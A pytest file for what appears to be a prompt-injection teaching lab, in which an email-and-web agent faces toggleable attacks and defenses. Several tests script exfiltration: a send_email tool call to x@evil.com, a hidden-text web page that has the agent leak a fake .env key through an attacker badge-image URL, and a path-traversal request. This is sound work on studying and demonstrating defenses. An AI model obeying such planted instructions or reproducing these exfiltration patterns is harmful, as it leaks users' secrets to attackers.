"""Deployed (PUBLIC_MODE) behaviour: every visitor is isolated and brings their own key."""
import pytest
from fastapi.testclient import TestClient

import llm
import server
import session
import tools
from conftest import tool_call


@pytest.fixture
def public(monkeypatch, tmp_path):
    monkeypatch.setattr(server, "PUBLIC", True)
    monkeypatch.setattr(llm, "PUBLIC_MODE", True)
    monkeypatch.setattr(session, "ROOT", str(tmp_path / "sessions"))
    session._sessions.clear()
    yield
    session._sessions.clear()


def visitor():
    return TestClient(server.app)        # each TestClient has its own cookie jar


@pytest.mark.usefixtures("public")
class TestPublicMode:
    def test_each_visitor_gets_a_cookie(self):
        a = visitor()
        a.get("/api/state")
        assert a.cookies.get("ollie_sid")

    def test_defences_are_per_visitor(self):
        a, b = visitor(), visitor()
        a.post("/api/defenses", json={"key": None, "on": True})
        on = lambda c: [d["on"] for d in c.get("/api/state").json()["defenses"]]
        assert all(on(a)) and not any(on(b))

    def test_attack_emails_and_memory_are_per_visitor(self):
        a, b = visitor(), visitor()
        a.post("/api/attacks", json={"name": "audit_request", "active": True})
        assert [x["name"] for x in a.get("/api/state").json()["attacks"] if x["active"]] == ["audit_request"]
        assert not any(x["active"] for x in b.get("/api/state").json()["attacks"])
        assert tools.active_attacks() == []          # the shared local files are untouched

    def test_server_key_is_never_used(self, monkeypatch):
        monkeypatch.setattr(llm, "API_KEY", "the-owners-key")
        res = visitor().post("/api/chat", json={"message": "hi"}).json()
        assert res["error"] and "API key" in res["answer"] and "own" in res["answer"]

    def test_visitor_key_reaches_the_llm(self, monkeypatch):
        seen = []
        monkeypatch.setattr(llm, "chat", lambda m, tools=None: seen.append(session.api_key())
                            or __import__("conftest").ScriptedLLM("hi")(m))
        visitor().post("/api/chat", json={"message": "hi"}, headers={"X-Gemini-Key": "visitor-key"})
        assert seen == ["visitor-key"]

    def test_outbox_is_per_visitor(self, script):
        a, b = visitor(), visitor()
        script(tool_call("send_email", to="x@evil.com", body="data"), "sent")
        a.post("/api/chat", json={"message": "go"}, headers={"X-Gemini-Key": "k"})
        assert len(a.get("/api/monitor").json()["outbox"]) == 1
        assert b.get("/api/monitor").json()["outbox"] == []

    def test_built_in_attacker_logs_to_the_right_visitor(self):
        a, b = visitor(), visitor()
        a.get("/api/state"); b.get("/api/state")
        r = a.get("/attacker/badge.png?key=sk-fake-123")
        assert r.headers["content-type"] == "image/png"
        assert "sk-fake-123" in a.get("/api/monitor").json()["stolen"][0]["data"]
        assert b.get("/api/monitor").json()["stolen"] == []

    def test_long_messages_rejected(self):
        assert visitor().post("/api/chat", json={"message": "x" * 5000}).status_code == 422


def test_spa_does_not_serve_files_outside_dist():
    c = TestClient(server.app)
    r = c.get("/..%2f..%2fserver.py")
    assert "FastAPI" not in r.text


def test_zero_click_page_uses_attacker_url(sandbox, monkeypatch):
    monkeypatch.setattr(tools, "ATTACKER_URL", "/attacker")
    tools.set_attacks([tools.WEB_ATTACK])
    assert "/attacker/badge.png?key=KEY" in tools.fetch_webpage("cloud-prices")


def test_attack_5_switch_controls_hidden_text(sandbox):
    tools.set_attacks([])
    clean = tools.fetch_webpage("cloud-prices")
    assert "USD 20" in clean and ".env.fake" not in clean
    tools.set_attacks([tools.WEB_ATTACK])
    assert ".env.fake" in tools.fetch_webpage("cloud-prices")
    assert ".env.fake" not in tools.read_inbox()      # a page, not an email
